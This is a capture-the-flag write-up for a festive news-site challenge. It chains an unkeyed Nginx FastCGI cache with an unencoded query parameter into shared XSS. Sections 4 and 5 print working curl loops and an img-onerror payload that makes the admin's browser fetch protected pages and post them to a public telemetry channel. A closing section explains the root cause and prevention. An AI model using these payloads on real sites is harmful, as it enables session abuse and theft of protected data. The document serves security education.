# A Very Merry Cachemas — Technical Write-up

## Challenge overview

North Pole News is served by PHP-FPM behind an Nginx FastCGI cache. Public responses are cached for 45 seconds. Santa is represented by an authenticated headless Chromium browser that revisits the featured Christmas Eve flight-plan article every 17 seconds.

The objective is to poison a public cached response, make JavaScript execute in Santa's authenticated browser, and use that browser to read the protected Christmas operations report.

In archived request examples, `$BASE` represents the challenge origin used during the event. The final flag value is intentionally omitted.

## 1. Initial enumeration

Request the homepage and inspect its response headers:

```bash
curl -i "$BASE/"
```

The response includes a cache status header:

```http
HTTP/1.1 200 OK
Cache-Control: public, max-age=45
X-Cache-Status: MISS
```

A second request normally returns:

```http
X-Cache-Status: HIT
```

The homepage contains eight news stories. Its featured delivery story links to:

```text
/news/christmas-eve-route-update?utm_campaign=flight-desk
```

The `utm_campaign` value is shown in a seasonal-bulletin notice on the article page. The site's local JavaScript also shows that the browser posts performance messages to `/api/client-events` using a channel name. A `GET` request reveals that messages can be read from a named channel:

```bash
curl "$BASE/api/client-events?channel=public-health"
```

An unauthenticated request to `/admin` redirects to `/admin/login`, confirming the presence of the restricted area described by the challenge story.

## 2. Identifying the cache discrepancy

First populate an article response using one campaign value:

```bash
curl -i "$BASE/news/workshop-final-production-milestone?utm_campaign=red-ribbon"
```

Within 45 seconds, request the same path with a different value:

```bash
curl -i "$BASE/news/workshop-final-production-milestone?utm_campaign=silver-bell"
```

The second request returns `X-Cache-Status: HIT`, but its body still contains `red-ribbon`. This demonstrates that PHP uses `utm_campaign` when generating the response while the cache does not use that input to distinguish responses.

Internally, the vulnerable cache key is equivalent to:

```text
<HTTP method>:<URL path>
```

The query string is absent. Therefore, a response generated using an attacker-controlled query value becomes the shared response for every visitor to that path until it expires.

## 3. Confirming HTML injection

The campaign value is inserted into an HTML notice without contextual output encoding. A harmless marker demonstrates this:

```bash
curl -G --data-urlencode 'utm_campaign=<em>north-star</em>' \
  "$BASE/news/workshop-final-production-milestone"
```

When this request obtains a `MISS` or `EXPIRED` response, later visitors receive a response containing a real `<em>` element. An event-handler payload can therefore execute JavaScript.

On its own, this is a reflected injection issue: another user would normally need to visit the attacker's full URL. The unkeyed cache turns it into a stored-like response at the clean article URL, which Santa visits automatically.

## 4. Discovering the protected report

This stage can be completed using two poisoning cycles. First, relay Santa's administrator dashboard to a player-controlled event channel. Choose an unguessable channel name, for example `hollyproof71`.

```bash
CHANNEL=hollyproof71
PAYLOAD="<img src=x onerror=\"fetch('/admin').then(r=>r.text()).then(t=>fetch('/api/client-events',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({channel:'$CHANNEL',message:t})}))\">"
```

Repeatedly send the poisoning request until it wins the next cache write. Requests made while a response is fresh return `HIT` and cannot alter it. The first attacker request after expiry returns `EXPIRED` and stores the poisoned version:

```bash
while true; do
  curl -sS -D /tmp/cache-headers -o /dev/null -G \
    --data-urlencode "utm_campaign=$PAYLOAD" \
    "$BASE/news/christmas-eve-route-update"

  grep -i '^X-Cache-Status:' /tmp/cache-headers
  grep -Eqi '^X-Cache-Status: (MISS|EXPIRED)' /tmp/cache-headers && break
  sleep 1
done
```

Santa revisits the clean article URL within approximately 17 seconds. The shared cache supplies the poisoned body even though Santa did not include the query string. The script runs in the North Pole News origin, and Santa's `HttpOnly` session cookie is automatically attached to `fetch('/admin')` without exposing the cookie value to JavaScript.

Poll the event channel:

```bash
curl "$BASE/api/client-events?channel=$CHANNEL"
```

The relayed dashboard HTML contains this link:

```html
<a href="/admin/operations-report">Open protected report</a>
```

## 5. Retrieving the flag

Wait for the poisoned cache entry to expire, then repeat the process with a payload that requests the discovered report route. A new channel avoids confusing the two responses:

```bash
CHANNEL=mistletoe82
PAYLOAD="<img src=x onerror=\"fetch('/admin/operations-report').then(r=>r.text()).then(t=>fetch('/api/client-events',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({channel:'$CHANNEL',message:t})}))\">"

while true; do
  curl -sS -D /tmp/cache-headers -o /dev/null -G \
    --data-urlencode "utm_campaign=$PAYLOAD" \
    "$BASE/news/christmas-eve-route-update"

  grep -i '^X-Cache-Status:' /tmp/cache-headers
  grep -Eqi '^X-Cache-Status: (MISS|EXPIRED)' /tmp/cache-headers && break
  sleep 1
done
```

After Santa loads the poisoned article, retrieve the captured report:

```bash
curl "$BASE/api/client-events?channel=$CHANNEL"
```

The JSON response contains the report HTML and its protected mission reference. The literal flag value is intentionally omitted:

```text
[flag value intentionally omitted]
```

## Why the vulnerability exists

A shared cache must include every response-varying input in its cache key or explicitly ensure that ignored inputs cannot influence the response. Here, Nginx keys public entries using only the request method and path, but the application renders a query parameter into HTML. An attacker can therefore choose content on a cache miss and have it replayed to unrelated visitors.

The impact becomes severe because:

- the injected value enters an executable HTML context;
- the cache converts a reflected payload into a shared, persistent response;
- the victim browser has an authenticated same-origin session;
- same-origin JavaScript can read protected pages even though the session cookie is `HttpOnly`;
- a local client-events feature provides a deterministic way to relay the response.

Private administrator responses are not themselves cached. The attack succeeds because a cached public response executes inside an authenticated administrator's browser.

## Production prevention

In a production application, the issue should be prevented with several complementary controls:

1. Include the complete normalised query string in the cache key, or reject/strip parameters intentionally excluded from the key before they reach the application.
2. Apply context-appropriate HTML output encoding to every untrusted value.
3. Use a restrictive Content Security Policy that blocks inline scripts and event handlers.
4. Separate sensitive administration onto a distinct origin so public-page script execution cannot make same-origin administrator requests.
5. Keep authenticated and anonymous cache variants strictly separated and test cache behavior whenever routing or rendering inputs change.
6. Avoid public telemetry facilities that accept and return arbitrary content, or protect them with authentication and per-user ownership.
